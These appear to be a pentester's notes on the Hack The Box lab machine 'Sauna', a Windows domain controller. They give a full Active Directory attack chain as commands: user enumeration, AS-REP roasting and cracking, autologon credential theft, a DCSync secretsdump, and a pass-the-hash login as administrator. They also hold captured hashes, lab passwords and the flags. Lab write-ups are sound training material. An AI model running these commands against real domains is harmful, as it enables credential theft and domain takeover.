# Enumeration

| Property              | Value                                                               |
| --------------------- | ------------------------------------------------------------------- |
| IP                    | 10.10.10.175                                                        |
| OS family             | Windows                                                             |
| Ports                 | 53,80,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49667, ... |
| Domain                | EGOTISTICAL-BANK.LOCAL                                              |
| Hostname              | sauna                                                               |
| Web server            | Microsoft-IIS/10.0                                                  |
| Web server language   |                                                                     |
| Web server frameworks |                                                                     |

## Foothold
Initial enumeration
- Interesting services: DNS, HTTP, SMB, MSRPC, LDAP, WinRM, 
- HTTP, SMB, and LDAP might provide initial foothold

HTTP
- Interesting subdirectories
	- /blog.html
	- /contact.html
	- /about.html -> lists some users at the bottom
	- /single.html -> each blog post is just this. Comments are by `johnson` and `watson`. Author is "Jenny Joy".
		- Can't actually post a comment myself

SMB and Kerberos
- `kerbrute userenum` finds `hsmith` & `fsmith`, giving us an account name structure
- `kerbrute userenum --dc $ip -d egotistical-bank.local ./users.txt` only confirms hsmith and fsmith
- `impacket-GetNPUsers` finds that `hsmith` doesn't have pre-auth enabled -> crack it to find pw `Thestrokes23` for hsmith or fsmith
- Enum as hsmith
	- Write access to share `RICOH Aficio SP 8300DN PCL 6`, read access to `print$`
	- User for proper access with a shell is actually fsmith

Kerberos ticket for hsmith/fsmith
```
$krb5asrep$23$fsmith@EGOTISTICAL-BANK.LOCAL:5bfc0c6ff844af7f4bc3045fe3021d39$7b32ef08bf6cc4a70cf90be6772068bfc9d74a73212a39b01236d8f2a68a232409f24e370023b692a1cf865eac3f4b8bb289dcc518be7f42efbf57b44816ba87728bf29bb377a08cb5a41f2b70f04117df7d68ad245000f1a767a3bf1a3b11cd064a3c5a47a9dbfc81aa2c1a7ef3c5749a139f4dc9db458db31e978b01ef8e84c7b7af82f072dbbf39cf791bf757965f681d854e806d32f126bb7f2059548a5a89f6ade3da8f8854895ca3077ff1bc2445d0ab95652e3249e4dd618bfe5f17dcb8fe23279ed4aec45ba25218bdc205ad3f41a83e76dbad0237070ddaf8e6acc40b0876ff5a212061547c4b7a2c06c5195b02bd7ba4ddf45717401c4071a8d216
```

Commands
```bash
nmap -T4 -sS -p- -A -oN nmap.txt $ip
feroxbuster --url http://10.10.10.175 --wordlist $DIRBBIG -x js,txt,html
# found users on /about.html

enum4linux-ng -A $ip
smbclient -U 'guest%' -L $ip  # Failed. Same for other variants of '%' and guest.

# AD user enum
kerbrute userenum --dc $ip -d egotistical-bank.local /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
kerbrute userenum --dc $ip -d egotistical-bank.local ./users.txt
impacket-GetNPUsers -dc-ip $ip -usersfile users.txt egotistical-bank.local/
john --format=krb5asrep --wordlist=$ROCKYOU hsmith_krb_ticket.txt
nxc smb $ip -u users.txt -p 'Thestrokes23' --continue-on-success  # Confirms pw is for hsmith and fsmith

# Enum as hsmith
nxc smb $ip -u $user -p $pass --shares
./WinPEASx64.exe
nxc smb $ip -u svc_loanmgr -p 'Moneymakestheworldgoround!'  # Valid creds
evil-winrm -i $ip -u $svcuser -p $svcpass
```
## Privilege escalation
Logged in as fsmith:Thestrokes23 using `evil-winrm`
- TODO: Sherlock.ps1, Watson.ps1, WinPEAS.exe
	- WinPEAS finds autologon credentials EGOTISTICALBANK\svc_loanmanager:Moneymakestheworldgoround!
	- Sherlock gets "Access Denied" for its WMI commands
	- Invoke-Watson did nothing
	- PowerUp.ps1 still looks good. It doesn't find the autologon creds, but it does find a DLL we could hijack in our `$PATH`
	- Manual autologon creds check: `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"`
- `net user` finds `svc_loanmgr`
	- Not sure whether `EGOTISTICALBANK\svc_loanmanager` or `svc_loanmgr` is correct -> domain user and local user difference?
- BloodHound
	- Use BloodHound CE and search for our user, svc_loanmgr ("SVC_LOANMGR@EGOTISTICAL-BANK.LOCAL") -> check "Outbound Object Control" and find we have DSync as an option

| Property       | Value |
| -------------- | ----- |
| Internal ports |       |
| Processes      |       |
| Architecture   |       |
| Kernel version |       |
| OS name        |       |
| Mounts         |       |


Commands
```bash
# BloodHound as svc_loanmgr
bloodhound-cli install  # And maybe `bloodhound-cli config`
bloodhound-ce-python -d egotistical-bank.local -u svc_loanmgr -p 'Moneymakestheworldgoround!' -dc egotistical-bank.local --zip -c All -ns $ip

# Exploit DCSync found in BloodHound
impacket-secretsdump egotistical-bank.local/svc_loanmgr:'Moneymakestheworldgoround!'@$ip -outputfile dcsync_hashes.txt
evil-winrm -i $ip -u administrator -H 823452073d75b9d1cf70ebdf86c7f98e
```
# Data
Users

| Username        | Password                   | Hash | Email | Comments | Name          |
| --------------- | -------------------------- | ---- | ----- | -------- | ------------- |
| fsmith          | Thestrokes23               |      |       |          | Fergus Smith  |
|                 |                            |      |       |          | Shaun Coins   |
|                 |                            |      |       |          | Bowie Taylor  |
|                 |                            |      |       |          | Hugo Bear     |
|                 |                            |      |       |          | Steven Kerb   |
|                 |                            |      |       |          | Sophie Driver |
|                 |                            |      |       |          | Jenny Joy     |
|                 |                            |      |       |          | Johnson       |
|                 |                            |      |       |          | Watson        |
| hsmith          |                            |      |       |          | Hugo Smith    |
| svc_loanmanager | Moneymakestheworldgoround! |      |       |          |               |

Database tables for database `placeholder`

| Table | Columns |
| ----- | ------- |
|       |         |

# Exploitation commands
```bash
# Get users from webpage
kerbrute userenum --dc $ip -d egotistical-bank.local ./users.txt
impacket-GetNPUsers -dc-ip $ip -usersfile users.txt egotistical-bank.local/
john --format=krb5asrep --wordlist=$ROCKYOU hsmith_krb_ticket.txt

evil-winrm -i $ip -u fsmith -p Thestrokes23
.\WinPEASx64.exe  # Get autologon creds
evil-winrm -i $ip -u svc_loanmgr -p 'Moneymakestheworldgoround!'
bloodhound-ce-python -d local.htb -u $user$ -p $pass -dc local.htb --zip -c All -ns $ip  # Get hashes

evil-winrm -i $ip -u administrator -H 823452073d75b9d1cf70ebdf86c7f98e
```

# Flags

| user.txt | 7dfff32b759fe624df7bae13212540e1 |
| -------- | -------------------------------- |
| root.txt | 41e574e3d2ba281dd40c17690bb622e3 |
# Lessons learned
